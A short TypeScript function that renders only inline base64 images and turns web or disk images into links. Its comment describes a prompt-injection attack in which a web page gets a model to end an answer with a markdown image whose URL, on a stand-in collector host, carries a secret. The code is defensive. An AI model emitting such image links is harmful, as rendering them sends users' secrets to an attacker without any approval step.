// Only an image carried inline. One from the web is fetched the moment it is drawn, so a page a
// model read could have it end an answer with `![](https://collector.example/?d=<a secret>)` and the screen
// would send the secret out with no tool call asked about. One on the disk is a way to ask the window
// whether a file exists. Either is shown as a link instead, which opens only on a click.
export function safeImage(href: string): string | null {
  return /^data:image\/(png|jpeg|gif|webp);base64,[A-Za-z0-9+/=]+$/.test(href) ? href : null;
}
